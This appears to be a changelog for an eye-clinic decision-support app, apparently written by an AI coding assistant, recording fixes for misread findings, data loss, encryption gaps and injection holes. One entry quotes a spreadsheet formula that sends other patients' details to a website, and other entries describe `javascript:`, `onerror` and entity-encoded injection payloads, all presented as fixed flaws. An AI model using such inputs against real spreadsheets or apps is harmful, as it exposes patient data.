### New engineering thresholds (all UNVERIFIED, in `knowledge/clinical-thresholds.js`)
`exclusion_demote_factor` 0.5 · `nondiscriminating_share` 0.5 ·
`derived_alert_partial_df_max` 5 · `urgent_sort_bonus` 0.02 ·
`second_problem_min_findings` 2 · `SCORE_WEIGHTS.unexplained_weight` 0.30.
Each row says what it does and how it was measured.

**Version:** app 1.7.0 (the same findings now give a different differential),
KB 1.4.1 (new settings rows only, so no sign-off goes stale).

---

## 2026-10-27 — Second full audit, part 3: findings that read "[object Object]", a drug list that made a diagnosis, and recovery

### Pressing "✓ Normal" could erase a recorded RAPD, and its red flag
The "✓ Normal" button fills the rest of a step with normal results. On the
**pupil**, **slit-lamp** and **motility** steps it overwrote fields that were
already filled, instead of only filling the blanks as the other steps do. On
the real engine: record a left RAPD, press "✓ Normal" to finish the pupil step,
and **the RAPD became "None" and the RAPD alert disappeared**. Corneal oedema,
AC cells or a restricted duction were replaced in the same way. All templates
now fill blanks only. An untouched step fills exactly as before, because those
fields already default to normal. A new test checks every field of every
template.

### "Not sure if it's flashes or floaters" switched the red flag off
The chief-complaint reader drops whatever follows "no/not/never" in a phrase,
so that "no flashes" is not read as flashes. Hedges were caught by the same
rule. "Not sure if it is flashes or floaters" and "no idea why I see flashes
and floaters" lost both symptoms, **and the flashes + floaters red flag with
them** (measured on the real engine). "Not sure", "not certain", "no idea",
"not only" and "not just" are now read as doubt, not denial. "Denies flashes"
and "no pain" are still negated.

### Other clinical fixes
- **Idle auto-lock could discard an exam and say it was saved.** Locking signs
  out, which clears the open exam. If the save just before the lock was refused,
  the exam was thrown away, and the message still said "Your work was saved".
  The screen still locks, but the unsaved exam is now kept in that browser tab
  and given back, and saved again, when the **same** clinician signs in. The
  message tells the truth either way.
- **Sign-offs baked into the app could vouch for changed content.** Exporting
  sign-offs into `knowledge/verified.js` dropped each condition's content
  fingerprint, and those entries were trusted forever, so a later change to a
  signed-off condition kept your signature. The fingerprint is now exported,
  and built-in sign-offs are checked at start-up like the ones on your device. A
  sign-off without a fingerprint now asks for re-review instead of counting as
  verified. (The built-in list is empty today, so nothing you signed is affected.)
- **Trend charts spaced visits evenly**, so a pressure rise over two weeks drew
  exactly like the same rise over two years. Points are now placed by date, and
  the chart says so.
- **Two knowledge-base version numbers.** The loader kept its own KB version,
  "1.1.0" from July, which nothing updated. Every visit since July recorded
  "KB 1.1.0" as the knowledge base that produced its differential, so the
  replay screen could never show that the knowledge base had changed. The
  cloud-update check also compared against 1.1.0, so an **older** published
  bundle numbered 1.2.0 would have replaced the newer built-in knowledge base.
  There is now one number (`KB_VERSION`), and the publishing script warns when a
  version would be ignored.
- **A false "contradiction" on the first slit-lamp finding of every exam.**
  The check compared every slit-lamp finding with the cornea and lid fields,
  and a new exam starts with those pre-filled as "Clear" and "WNL". So tapping
  blepharitis, an ordinary finding next to a clear cornea, raised an
  **error** blaming a "Normal quick-fill" nobody had pressed (seen in the real
  app). Each finding is now checked only against its own structure. "Cornea:
  Clear" next to an epithelial defect is still flagged.
- Wording: the readiness panel said cloud sync encrypts "names/MRNs"; it
  encrypts the whole record. The AI-proxy field suggested an address that the
  page's own security policy would block; it now suggests one that works.
- **Dry-eye score (OSDI).** Every tap stored a running score, so after one
  answer the chief-complaint badge and the dry-eye clinic's "already recorded"
  strip showed, say, "100 · Severe Dry Eye", while the questionnaire said
  "answer all 12". A score and severity are now shown only when the
  questionnaire is complete; until then it shows "n/12 answered". Items 6–12
  now offer **N/A**, as the published form does, and N/A items are left out of
  the count. Without it a non-driver could never finish the form, or had to
  answer 0, which lowered the score. (Flagged for your confirmation.)
- **Exclusion rules.** A blank or punctuation-only entry in a condition's
  exclusion list (e.g. "-", or an empty string in a published KB update) would
  have **removed every non-urgent condition** from the differential whenever
  that condition scored highly. Such entries are now ignored.
- **Plausibility checks** now also cover corneal thickness entered as
  Pachymetry on the Investigations page. A test that claimed to check "the range
  set is flagged for clinical review" asserted nothing, and now does.

### Recorded findings printed as "[object Object]"
Since findings were given an eye (for example "Hypopyon, OD"), each one has
been stored as a pair: the finding and the eye. Several places still treated
it as plain text, and printed **"[object Object]"** instead of the finding:
- the **SOAP note** ("Anterior segment: [object Object]");
- the **patient chart** (slit-lamp and fundus findings);
- the **AI remarks summary**;
- **teaching cases**: their filter chips, their quiz clues and the line under
  each case.

On the slit-lamp and fundus pages, **each tap on a finding also closed its
section** and hid the count, because the count looked for plain text.

All of these now read findings through one helper,
`recFindingTexts()` in `js/clinical-record.js`, and show "Hypopyon (OD)". This
was confirmed in a real browser. It went unnoticed because every test used the
old plain-text form. There are now tests in the current form, plus a check
that fails if any module reads the raw list as text again. The training
simulator also no longer adds a second copy of a finding that the student has
already tapped.

### A medication list alone produced a dry-eye differential
Drugs that can cause dry eye (isotretinoin, SSRIs, anticholinergics) added
the token `dryness`. That token means dryness **the patient reports or the slit
lamp shows**, and the dry-eye conditions **require** it. Measured on the
real engine, "sertraline 50mg" with nothing else produced Dry Eye
(Evaporative), Dry Eye (Aqueous Deficient) and Exposure Keratopathy. The drug
no longer adds `dryness`. Nothing real is lost: when the patient does have
dryness, the symptom or finding already adds that token. The dry-eye risk
still shows in the medication review. A malformed medication entry can also
no longer stop the engine from collecting its findings. Flagged for your
review: a steroid in the medication list **alone** still produces "Drug-induced
Cataract (Steroid)", because that condition requires only a steroid history.
That is a clinical design choice, so it is yours to decide (NEEDS_REVIEW.md).

### Recovery after the browser's storage is wiped
When the browser's storage is wiped, Entopic restores from its second copy.
Recovery restored old backup snapshots alongside the live records, in no
particular order, and they filled the space. In a real browser with a
400-visit clinic, **only 368 visits came back**. Snapshots are now left out
and the essential records go first, so all 400 come back.

### Archives could not actually be restored
The archive screen offered a restore, but restoring a backup refused archive
files, and nothing called the archive restore at all. Archive files now
restore through the normal backup import, and each archive has a "Restore from
this device's copy" button.

### Smaller fixes
- The on-screen error banner said "your data is saved" even when the device
  was refusing to save. It now tells the truth, and **Reload saves first**, and
  asks before discarding unsaved work.
- The app reported version 1.5.0 / KB 1.3.1 for three months of changes. The
  checks only enforce a version bump on pull requests, and none were opened. It
  is now 1.6.0 / KB 1.4.0. Sign-offs are not affected, because they follow each
  condition's content, not this number.
- **The browser checks could no longer run.** The automated browser checks
  (XSS sweep, patient journey, accessibility and others) named an exact
  Chromium folder and an exact parser location. When the container updated,
  every one of them failed before opening a page. `tools/lib/browser.js` now
  finds both. The accessibility check also always tested the
  `/home/user` copy, whatever copy it was run from. It now tests its own copy.
- The event bus could not be confused by an event named like a built-in
  property.

### Verified
1,452 unit tests pass. Each new test fails on the previous code. All 8
browser journeys, all 9 stress suites and the token-registry check pass.
`npm run audit` still reports the one known exclusion target that waits for
clinical review (Dry Eye → "acute_keratitis").

---

## 2026-10-27 — Second full audit, part 2: the server, the cloud, and copies nobody counted

### CI had not run a single test since 24 September
The automatic test run on GitHub used Node 20, but the test command (changed
in my September audit) needs Node 21 or later. Every push since then failed at
"Could not find tests". **No test ran in CI for a month.** That was my
mistake: I relied on running tests myself and never checked CI. All the tests
did pass when run locally, but the independent gate was blind. Fixed, and CI
now fails loudly if no tests run at all. It is green again.

### The database (checked on a real PostgreSQL 16, not just read)
I ran every migration on PostgreSQL 16 with Supabase's roles, then acted as a
visitor, a member of each clinic, and an outsider. Four real problems:
- **Anyone holding the project's public key could list every clinic's orphaned
  visit ids.** A database view ignored the per-clinic rules. Fixed.
- **Joining a clinic did not work, and could not be made safe.** New clinics
  never got a join code. Old ones had 6-character codes that could be guessed
  with no limit, and a guessed code gave a stranger permission to delete the
  clinic's records on every device. No screen ever showed the code anyway.
  Now every clinic gets a 12-character code, guessing is limited to 10 tries an
  hour, and an administrator can show the code from the Cloud card. A wrong
  code no longer reports "Joined".
- Audit entries could be written as "nobody". The server now stamps who wrote
  them.
- Any user could give themselves the institutional (paid) tier. Closed.

All of this is in `db/migrations/006_security_hardening.sql`, **which you need
to run once on your Supabase project**. `tools/db/verify-migrations.js` runs
25 checks on a real database; without 006, 11 of them fail.

### Copies of patient records that the vault did not protect
With encryption on, these were still stored in plain text on the same
device:
- **Automatic backup snapshots**: up to seven full copies of every patient,
  visit, account and audit entry.
- **The on-device copy each archive keeps.**
- **Attached files**: scans, photographs and PDFs, often with the patient's
  name on them.
- The copy made before a future data migration (none has run yet).

All of these are now encrypted with the vault key. Copies made before
encryption was turned on are encrypted the next time the vault opens, and
they are decrypted again before encryption is turned off.

### Attachments were uploaded to the cloud unencrypted, without consent
As soon as anyone signed in to cloud sync, each attached file was sent as
it was, under its **original filename** (often the patient's name). It did not
wait for the patient-data consent, and it was not encrypted, although every
patient record is held to both and the cloud panel says "the cloud only ever
stores ciphertext". Attachments now follow the same rules as records: consent
first, encrypted with the clinic key, stored under a meaningless id.

### Other fixes
- **The old copy of every visit was never removed.** When visit storage was
  reorganised in August, the old combined copy was meant to be removed after
  one session, but nothing did it. It used half the storage headroom, and
  **deleted patients' visits stayed in it**. It is now removed safely at the
  next start.
- **One damaged visit could stop the clinic starting new visits.** It was
  treated as "the visit list is damaged", which blocked every new exam. A
  damaged visit is now kept, set aside and reported, while work carries on.
- **Patient and visit ids could collide between clinics.** They were the
  time to the millisecond, so two clinics could collide, and another clinic
  could deliberately take an id and block your sync. New ids carry random
  digits.
- **Live sync opened a new connection** on every restart, network blip or
  unlock, and never closed the old ones. Now one at a time.
- **Withdrawing research consent** reported the data as deleted before it
  was. It is now deleted at once, and a failure is reported.
- **The AI proxy example was an open relay.** Anyone who found a deployed
  copy could spend your Anthropic credit. It now needs a token or a signed-in
  user of your Supabase project, and only allows chosen models. The app also
  gained the proxy settings it was missing; before, they could only be set
  from developer tools. The recommended host is a Supabase Edge Function,
  which Entopic's security policy already allows.
- AI features no longer require a key in the browser when a proxy is set up.
  Before, the recommended setup turned the AI features off.

---

## 2026-10-27 — Second full audit, part 1: device encryption and passwords

You asked me to audit everything. This round starts with the parts the
September audit never opened. The first is the **record vault** (device
encryption), where a mistake can lose a clinic's records.

### One damaged record could lose the whole patient list (vault on)
If a single encrypted visit was damaged (for example a write cut off by a
crash or a full disk), the **correct passphrase was reported as wrong**. The
app was then left half-open: it counted as unlocked, showed no records, and the
next save wrote that near-empty list over the real one. Measured: 2 patients →
one damaged visit → unlock → one save → 1 patient.

Separately, the damaged-record protection added earlier (keep a copy, refuse to
overwrite, show a banner) **did not run with encryption on**. A cut-off
patient list was read as "no patients" and overwritten by the next save,
which is exactly the loss that protection was built to prevent.

Now each record is opened on its own. A damaged one is quarantined,
protected from overwriting and reported, while everything else opens normally.
The app is never left half-open.

### Turning encryption off silently threw away three secrets
The AI key, the cloud sign-in and the cloud encryption key are stored wrapped
with the vault key. Turning the vault off discarded that key without
unwrapping them first, so all three became unreadable. They are now unwrapped
first. If a damaged record stops the process partway, the message now says
what actually happened. Before, it claimed "wrong passphrase, nothing changed".

### Key strength — and a trap that would have locked every clinic out
- I checked OWASP's guidance at its source. It recommends **600,000** PBKDF2
  iterations for SHA-256. Entopic used 120,000 for staff passwords and
  210,000 for the vault and backups; the code comment called 210,000
  "OWASP-current for SHA-256", but that is close to OWASP's figure for SHA-512.
- The trap: the vault **ignored the count it had saved** and always used
  the current setting. Raising the setting would have made every existing
  vault and every backup file impossible to open with the correct passphrase.
  Each key now records its own count and is always opened with it.
- New keys, passwords and backup files use 600,000. Existing ones keep
  working and are strengthened automatically the next time they are opened
  successfully. Tested with a vault and a backup made the old way.
- The cloud-sync key (150,000 iterations, 8-character minimum) is **not**
  changed. Every device in a clinic must derive the same key, so changing it
  means re-encrypting the cloud copy. That is listed for your decision in
  `NEEDS_REVIEW.md`.

### The "default admin password" warning could never appear
The first sign-in with the published default stored it as an ordinary
credential, and the warning only checked whether *any* credential was
stored. By the time anyone could see the Admin panel, the warning had turned
itself off. The deployment-readiness panel then reported "**Changed from the
default**" for a device still using the password printed in the
documentation. The default is now flagged until a different password is
chosen. Signing in with it shows a warning, and it can't be re-chosen as the
"new" password.

### Also
- The cloud encryption key, if cached before the vault was turned on, now gets
  wrapped as soon as the vault opens. Before, it stayed in the clear until sync
  happened to load it.
- `js/local-vault.js` passed its size limit, so wrapped secrets and encrypted
  backup files now live in `js/vault-secrets.js` and `js/backup-crypto.js`.

Tests: 11 new vault tests and 3 new password tests. The damaged-record tests
fail on the previous code.

---

## 2026-09-25 — Full audit, part 13: certificates, teaching assignments, practice records

**Certificates (these go to employers and authorities):**
- **The contact-lens certificate printed spectacle powers as the lens
  power.** It took the patient's current correction whether they wore
  glasses or contact lenses. Above a few dioptres those powers differ
  (vertex distance). It now fills the lens power only if the current
  correction is contact lenses; otherwise the line is left blank for you to
  fill in.
- **The prescription certificate left out prism.** A certificate for a
  patient given prism read as if none was prescribed. Prism and base now
  print.
- **A draft certificate followed you to the next patient.** Start one for
  patient A, open patient B, and B's Certificates step showed, and printed,
  A's name and findings. A draft now belongs to the visit it was started in.
  The unsent investigation order (ticked tests and clinical question) had
  the same problem and is fixed the same way.
- The low-vision certificate's three blank lines to fill in never appeared.
  They do now.

**The printed report:** specialty-clinic sections (for example a screening
camp's "Refer urgently") printed **below the signature line**, outside what
you sign. They now print above it.

**Teaching:**
- An OSCE assignment for one area ("Glaucoma OSCE") ran stations from the
  **whole** knowledge base and credited them to that assignment. It now uses
  that area, or the named list.
- A later free-practice circuit was still credited to the last assignment.
  It no longer is.
- "Common" and "red flag" assignments picked cases at random, repeats
  included. Progress only counts different conditions, so the last few
  cases took many attempts. Unseen conditions are now served first.
- Due dates marked work **overdue for the whole of the due day** (the date
  was read as midnight UTC). Due now means the end of that day. The tutor's
  view shows the same case count as the students', which already takes
  account of how many cases the chosen area contains.

**Practice records:** "Clear practice exams" didn't tell your other devices,
so with sync on the records came back on the next sync. It also ignored
failed saves. It now works like a patient delete: every save is checked, it
either finishes completely or not at all, and your other devices are told.

Tests: `tests/certificates.test.js` (5), `tests/practice-clear.test.js` (2),
and 5 more in `tests/simulation-osce.test.js`. Each fails on the previous
code.

---

## 2026-09-25 — Full audit, part 12: investigation orders that didn't stay put

The investigations workflow works like this: order in the exam, perform in
the queue (often another person on another device), then sign off back in the
exam. Several things broke that hand-off:

- **Cancelling an order from the exam did nothing.** The cancel was saved, but
  the screen redrew from the exam's older copy of the patient, and the next
  autosave wrote that older copy back. The order came back.
- **Results and sign-offs could be undone.** If the patient was open in
  another window, that window's next autosave replaced the orders with its
  older list. Now the record store owns the orders: the exam's autosave
  never writes them, and the exam's copy is refreshed from the store.
- **Nothing about an order ever reached another device.** Cloud sync only
  sends a patient record after its "last changed" time moves, and order
  changes never moved it. So the technician's results never reached the
  ordering clinician's device, and nothing reported an error. Every order
  change now updates that time. Attaching a document to the patient had the
  same gap and the same risk of overwriting orders; both are fixed.
- **Uploading a report erased results typed during the upload.** The upload
  wrote back a copy of the order taken before it started. Each finished file
  now re-reads the order first.
- **The app said "Order raised" even when the save failed**, or when the
  patient no longer existed. Failed saves now say so. On a practice patient,
  the message no longer claims the order is in the shared queue, because
  practice records are kept out of it.
- **Rules tightened:** an order that has been started can't be cancelled,
  and a cancelled order can't be signed off.
- **Security:** an attachment record from a restored backup or a synced
  device could carry a `javascript:` link or an `onerror` payload. That
  payload ran when the file was opened or its thumbnail shown. Stored file
  links are now accepted only in the forms the app itself creates. Both
  attachment screens use one checked "open file" routine. Order labels, eye
  markings and statuses read from the record are escaped.
- Tests: `tests/investigations.test.js` (11) and file-store URL checks. Ten
  of the eleven fail on the previous code.

---

## 2026-09-24 — Full audit, part 11: 249 buttons that did nothing

- **Age-bracket review screen (admin):** every "which ages does this apply
  to?" button, all 249 of them, was dead. The code put a quoted name inside
  a double-quoted `onclick`, so the browser cut the attribute off halfway,
  leaving `ageBracketChoose("Vernal Keratoconjunctivitis",`. Clicking did
  nothing and showed no error. Fixed and checked in a real browser: before,
  the click made no call; after, `ageBracketChoose("Vernal
  Keratoconjunctivitis", "paediatric_age")` runs.
- **The same broken pattern** existed in the sidebar group toggle and in the
  simulation answer buttons. In the simulation buttons it was also an
  injection hole: a condition name containing `&quot;` could run code, because
  the browser decodes the entity before the handler runs. All three now use the
  shared `escAttrJs` escaper.
- **Simulation debrief data:** the record of the engine's top guesses saved
  `d.score`, a field that doesn't exist, so it was always blank. It now saves
  `d.prob`.
- **New gate, `tools/e2e/handlers.js`:** this opens every screen for every
  role, including admin tools and each exam step. It parses **every** `on…`
  attribute with a real JavaScript parser and checks that each function it
  calls exists. Result: 2,082 handlers, all valid. Run against the previous
  commit, it fails on the dead buttons.
- **XSS gate:** now also tests entity-encoded payloads (`&quot;`) and the
  simulation answer list. It checks by parsing the handler, not by pattern
  matching, so escaped text no longer triggers false alarms. 48 held, 0 broke.

---

## 2026-09-24 — Full audit, part 10: what goes to the AI, and what comes back

Only relevant if an AI key is configured (the engine never needs it).

- **What went out:** the structured identifiers (name, MRN, date of birth,
  contact details) were already kept out of AI requests. But free text went as
  typed — and the voice feature sent **what the patient said, verbatim**. "My
  name is Priya, call me on 98765 43210" went to the API. Every request now
  passes through one de-identification step first: the patient's own name, MRN,
  phone, email and address, plus anything shaped like an email, a phone number
  or a date of birth. Clinical numbers (a refraction, an acuity, pressures) are
  left alone — tested.
- **What came back:** the voice feature took the AI's "symptoms" and pushed
  them straight into the visit, unchecked — and only showed it 40 of the 153
  real symptom names, so it invented the rest. It also **replaced the
  patient's words with the AI's "medical" rewording**, which the engine then
  read as evidence — language the patient never used could become a finding.
  Now: the chief complaint stays in the patient's own words; the AI's wording
  is shown underneath with a **Use this wording** button (your choice, not
  automatic); only real symptom names are accepted; the history fields accept
  only the seven FOLDARQ letters.

---

## 2026-09-24 — Full audit, part 9: the knowledge base, checked for wiring

The 394 conditions still need your clinical review — that has not changed and
I have not touched their clinical content. What I checked is whether the
wiring is sound, and it mostly is:

- **No** duplicate conditions, **no** condition that contradicts itself (a
  sign both required and "against"), **no** two conditions defined so alike
  the engine could never tell them apart, and **every** one of the 153 symptom
  chips and 202 exam-finding chips feeds at least one condition.
- **Fixed — two controls that did nothing:** the "Course" selector's
  *Variable* and *Stable* are exactly what 11 conditions and 1 condition list
  in their timing, but choosing them never matched (Variable became
  "intermittent" only; Stable produced nothing).
- **Fixed — one sign that could not be recorded:** keratic precipitates are a
  confirmatory sign for Anterior Uveitis and Uveitic Glaucoma, but nothing on
  any screen produced them. Typing "KPs" or "keratic precipitates" in the
  cornea box now does. Every sign the knowledge base relies on can now be
  entered — and a test keeps it that way.
- Also closed a family of latent bugs across 19 modules: lookup tables that
  would treat a record id like "toString" as a match. In the archive, that
  could replace a visit that was never archived with a stub; restoring an
  archive could put one patient's visit into another patient's chart if the
  file didn't match. Both fixed and tested.

---

## 2026-09-24 — Full audit, part 8: spreadsheet exports and patient deletion

- **CSV exports could carry a live spreadsheet formula.** A cell starting with
  `=`, `+`, `-` or `@` runs as a formula when the file is opened in Excel or
  Sheets; a patient name or complaint entered (or restored from a crafted
  backup) as `=HYPERLINK("https://…"&A2,"open")` sends the neighbouring cells —
  other patients' details — to a website on one click. Such cells are now
  opened as text. Real numbers keep their sign: a sphere of `-3.00` is still a
  number.
- **Deleting a patient** wrote its safety snapshot to Downloads **unencrypted
  even with record encryption on** (the restore already encrypted its copy),
  and ignored whether the deletion writes worked — a refused write still
  removed the patient, logged "deleted" and told other devices to delete it
  too. Both fixed. Note: **there is currently no button anywhere in the app
  that deletes a patient** — the function exists but nothing calls it. Whether
  to add one (e.g. for erasure requests) is your call — see `NEEDS_REVIEW.md`.

---

## 2026-09-24 — Full audit, part 7: restoring a backup, and saving a patient who has gone

### Restoring a backup could report success while failing
- The restore **never checked whether its writes worked**. On a full device it
  said "Restored 3,000 patients" having written none; and if writing stopped
  between patients and visits, the device was left holding the backup's
  patients beside its own old visits. Now accounts, patients, visits, settings
  and the audit trail are written **as one unit**: if any of them fails, the
  previous records are put back, and the message says the backup was NOT
  restored and which part failed.
- A damaged entry in any of the optional parts (personal conditions,
  competency logbook, …) used to throw an error that landed in a message saying
  **"NOTHING was replaced — your records are untouched"** — shown *after* the
  patients and visits had been replaced. Each optional part now succeeds or
  fails on its own and is named if it fails; "nothing was replaced" is shown
  only when that is true (the safety copy could not be made).

### A save whose patient had vanished said "saved"
If the open patient's record had been deleted on another device (or the store
came back empty), the save found nobody to write to and still reported success
— every change to the patient's details silently lost. It now reports that the
patient is no longer in the record store.

---

## 2026-09-24 — Full audit, part 6: age vs date of birth, and a dead privacy path

- **Age and date of birth could disagree silently.** The engine reads only the
  typed age; the date of birth was stored but never used. A stale age beside a
  correct DOB quietly changed every age-based rule. Now: entering a DOB fills
  an empty age; if both are present and differ by a year or more, the
  contradiction checker says so; an impossible or future DOB is flagged. The
  age is calculated from the calendar date itself — the usual shortcut reads
  the date as midnight GMT, which makes someone seen on their birthday a year
  too young anywhere west of Greenwich.
- **The final prescription was never checked** for a cylinder with no axis
  (or prism with no base) — only the subjective was. Since the final is what
  now prints, both are checked.
- **Removed an unused "anonymised encounter" builder** that had no consent
  step, no size limit and no way to withdraw a patient. The research corpus
  replaced it long ago, but it was still in the code for someone to wire back
  in, and the architecture document still described it as active.

---

## 2026-09-24 — Full audit, part 5: the report, the letter, and code-injection gaps

### The clinical report and referral letter
- Findings are stored as "finding + which eye" since an earlier update, but the
  report and letter still printed them as a plain list — so **the anterior
  segment and fundus findings printed as "[object Object], [object Object]"**.
- The report was dated the day it was **printed**, not the day of the exam —
  re-printing an old visit misdated a clinical document. (The prescription had
  this fixed already; the report didn't.)
- A left-eye-only acuity, or a left-eye-only cup:disc, left the section out.
- The letter's "VA: OD … OS …" line mixed best-corrected and unaided acuity
  with nothing to say which — one eye's corrected vision beside the other's
  uncorrected vision reads as a large difference that isn't there. Each is now
  its own labelled line.

### Places where text from a record could run as code
Rendered in a real browser with hostile values, then fixed:
- The **clinical report** printed typed values (VA, IOP method, findings…) as
  raw HTML — a crafted value ran code.
- A **saved drawing's image** was written into the page raw — a crafted
  "image" ran code, both on the page and in the full-size view.
- **Patient and visit ids** were written into click handlers raw — a crafted
  id in a restored backup ran code from the patient list and chart.
- Fifteen click handlers used a home-made escape that forgot the backslash; a
  condition name starting with a backslash broke out in the validation and
  review screens. All now use the app's proper escape.

Where these come from in practice: restored backups, imported files, records
synced from another device, and clinician-written conditions shared with the
clinic. The injection test (`node tools/stress/xss.js`) now covers all of them
— 42 checks, 0 broken; on the previous version 6 of them break. It also got
smarter: it used to flag correctly-escaped text as an attack, so it now parses
each handler and only fails when the payload is actually live code.

---

## 2026-09-24 — Full audit, part 4: the paperwork now says what YOU decided

### The printed prescription ignored your final prescription
The Refraction page has a "④ Final prescription issued" section — but the
printed **Spectacle Prescription** read the *subjective* refraction. If you
prescribed anything different (a partial correction for a child, "keep current
Rx unchanged"), **the optician received the wrong powers**. The spectacle
advisor and certificates already used the final, so the app disagreed with
itself. Now the printout uses ④ when anything is written there (otherwise the
subjective), and says on screen which one it is printing. The report shows
both. A final written for one eye only prints the other as "not recorded" — the
two are never mixed.

### There was nowhere to record your own diagnosis
The Diagnosis step showed only the engine's list. The printed report called the
engine's top five the **"Assessment"**, and the referral letter sent its top
three as the **"Provisional Assessment"** — with no advisory wording anywhere
in the letter, so to the receiving clinician it read as *your* opinion. Three
other features (the audit trail, the archive, the "what would my condition
have caught" preview) were built to read your diagnosis from a field that
nothing ever wrote, so they quietly used the engine's guess instead.

Now the Diagnosis step has a **Clinician's diagnosis** box. **＋ Use** next to
any suggestion copies it in for you to edit; the engine never fills it. The
report and letter give your diagnosis as the clinical impression, and the
engine's list follows under "Decision-support differential (advisory)".

### The patient record left out the numbers
The continuous record (the chart's visit history) looked for field names that
don't exist — so it **never showed visual acuity, the add, TBUT or the
cup:disc ratio** for any patient. I found this by checking every field the code
reads against the list of fields a visit actually has; four were wrong in this
one file. Fixed, plus best-corrected and near VA, Schirmer, and the issued
prescription.

### Smaller fixes
- **Age 0** (an infant) got no chart recommendation on the VA page, and the BV
  page showed Hofstetter's expected amplitude for an **invented age of 25**
  when no age was recorded. Now: infants get the 0–2 recommendation; no age,
  no expected amplitude.
- **Cycloplegic timer:** an instillation time later than now (typed ahead)
  counted as "yesterday" — 1,410 minutes elapsed, "ready to repeat
  retinoscopy" before the drops were in. Now "not started".
- **Spectacle advisor:** lens thickness now follows the strongest meridian
  (it threw away the signs, so +2.00/−4.00 counted as 4 D); a pure astigmat
  is no longer told to "enter refraction data"; no crash without a patient.
- **Blue-light filters:** the advisor said they "reduce digital eye strain".
  The Cochrane review (Singh et al., 2023) found they may not. The claim is
  removed and the option is now "optional" — **please confirm the wording**
  (`NEEDS_REVIEW.md`).
- The Diagnosis page showed alert text unescaped (a clinician-authored urgent
  condition's name and reason reach it) — escaped now, like the advisory panel.

**Checks:** new `node tools/e2e/clinician-decision.js` (11/11; fails on the
previous version). 1,347 unit tests pass.

---

## 2026-09-24 — Full audit, part 3: a visit from an older version could not be examined

When you opened a saved visit, the app used its data exactly as saved. A visit
saved **before a section existed** — by an earlier version, restored from an
older backup, or synced from a device that hadn't updated — has no such section,
and every exam page that reads it crashed. The crash was caught by the safety
net that stops one broken panel taking down the app, so there was no obvious
error: you just got a stale panel or a "something went wrong" banner on **every
step** — VA, refraction, slit lamp, pupils, BV, fundus — and the report would
not open. The patient could not be examined in that visit.

Now a visit is brought up to date when it is opened: missing sections are
added exactly as a new visit would have them, **nothing you recorded is ever
changed**, and if a section held something unexpected (text where a set of
fields belongs), the original is **kept** alongside rather than thrown away.

Permanent check: `node tools/e2e/legacy-records.js` opens six kinds of
old-shaped visit and walks every step, save and the report. It reads the app's
own fault log — the first version of it listened only for browser errors and
reported everything clean, because the safety net was hiding them. On the
previous version it fails 7 of 10; now 10 of 10.

---

## 2026-09-24 — Full audit, part 2: dropdowns that forgot, and an age that counted as evidence

### Seven dropdowns showed the wrong thing after you chose
I wrote a browser test that picks **every option of every dropdown on every
exam step** (89 dropdowns, 490 options), lets the page redraw, and checks what
the dropdown shows. Seven failed. The record kept what you chose, but the
screen went back to the default — so **nystagmus showed "None" for a recorded
nystagmus**, saccades and pursuits "Normal", the fundus lens "90D", and a
contact-lens teaching record went blank. Anyone re-reading the screen would
believe it, and could "correct" it back. Van Herick and the RAPD grade stored
their long labels instead of the grade, which is how the closed-angle bug in
part 1 started.

All dropdowns now go through one helper that stores a proper value and
re-selects it. Records saved before this still display correctly (tested).
The test is permanent: `node tools/e2e/dropdowns.js`.

### Typing the patient's age doubled the confidence of a guess
The engine halves its confidence when an encounter has fewer than two pieces
of evidence. It counted *tokens*, and entering an age adds two or three
demographic tokens — so "distortion" alone scored Wet AMD **0.30 without an
age and 0.60 with one**. The same engine already declares that an age "is not
a clinical finding"; this rule now agrees. Two real findings score as before.

### One damaged personal condition could blank every differential
A single empty entry in your personal-conditions list (possible after an import
or a sync) made the engine fail to build any differential on the device. Bad
entries are now skipped; the rest still score. A condition whose "required"
list was a single word used to be read letter by letter — now ignored.

### For you to decide (added to `NEEDS_REVIEW.md`)
"Allergic Conjunctivitis rules out keratitis / uveitis" is matched by name
fragment, so whenever allergic conjunctivitis scores 0.5 or more it deletes
**all 10 non-urgent keratitis entries and all 14 uveitis entries** from the
list — herpes simplex and contact-lens keratitis included. Allergic eye disease
can itself cause keratitis. I have not changed it: whether a rule should delete
or merely down-rank is a clinical call.

**Tests:** 1,341 pass; `dropdowns` e2e 8/8 (13 of its 15 checks fail on the
previous version — the other two cover the engine half fixed in part 1).

---

## 2026-09-24 — Full audit, part 1: the engine was misreading what you record

You asked for every detail to be audited and fixed. I started where a mistake
costs most — how the diagnostic engine READS the exam — and ran the real engine
on ordinary entries rather than reading the code. It was wrong in three ways.

### A recorded 0 was treated as "not measured"
The engine read measurements as `parseFloat(x) || 999`, and in JavaScript 0 is
"falsy", so a **zero** fell through to "no value". For these tests zero is not a
blank — it is the *worst* result:

- **Van Herick 0 (closed angle)** produced nothing — no narrow-angle token and
  no "gonioscopy before dilation" warning — while grades 1 and 2 warned. (The
  dropdown also stored its label, "0 (Closed)", instead of the grade.)
- **TBUT 0 s and Schirmer 0 mm** — no dry-eye tokens; 3 s and 3 mm did.
- **0 D of accommodation**, **0 cpm facility** — ignored.
- **Age 0** — an infant got no paediatric token at all.

### A blank eye was treated as a 0
- **One normal exophthalmometry reading** (16 mm, other eye blank) "differed by
  16 mm" from the blank eye → proptosis → **Thyroid Eye Disease 0.67**.
- **Refracting the right eye first** (-3.00, left not yet done) → anisometropia.
- The **left eye's accommodative facility** was never read at all.

### Words were read as fragments, and "no" was ignored
- Cornea "**within** normal limits" → corneal **thin**ning.
- Rim "**no thinning**" / "**no notching**" → rim thinning (glaucoma evidence).
  Disc "pink, **no edema**" → disc edema. Gonioscopy "open, **not narrow**" →
  narrow angle → Plateau Iris. Motility "abduction **full**" → limited abduction;
  "with**out** restriction, looks **down**" → a third-nerve palsy position.
- "haemorrhage" (British spelling) never matched at all.
- **NVA typed in the gonioscopy notes** — which the box's own hint invites —
  was never read, so it raised **no rubeosis red flag**.
- The chief-complaint parser: **21 false symptoms in 38 ordinary complaints** —
  "routine eye tes**ting**" → burning, "eyelid tw**itch**ing" → itching,
  "**key**board" → distance blur, "retinal **tear**" → watering, "since last
  **night**" → worse in the evening, "welder's **flash** burn" → flashes (with
  "spots", an urgent retinal-detachment banner), a **head**ache → eye pain.
  Now 0 of 38, and 0 of 30 more phrases I wrote afterwards and did not tune on.
- Cover test "8Δ exo", "8 XP", "10 XT" — the way most people write it — did
  nothing; only "8 exo" worked.
- "Improves with correction" fired whenever the two acuities were *different*,
  including when corrected vision was **worse**.

### A family history of diabetes was read as the patient's diabetes
Tick "Diabetes" under **family** history and the engine treated the patient as
diabetic — enough to list **Diabetic Macular Edema** for anyone with distortion.
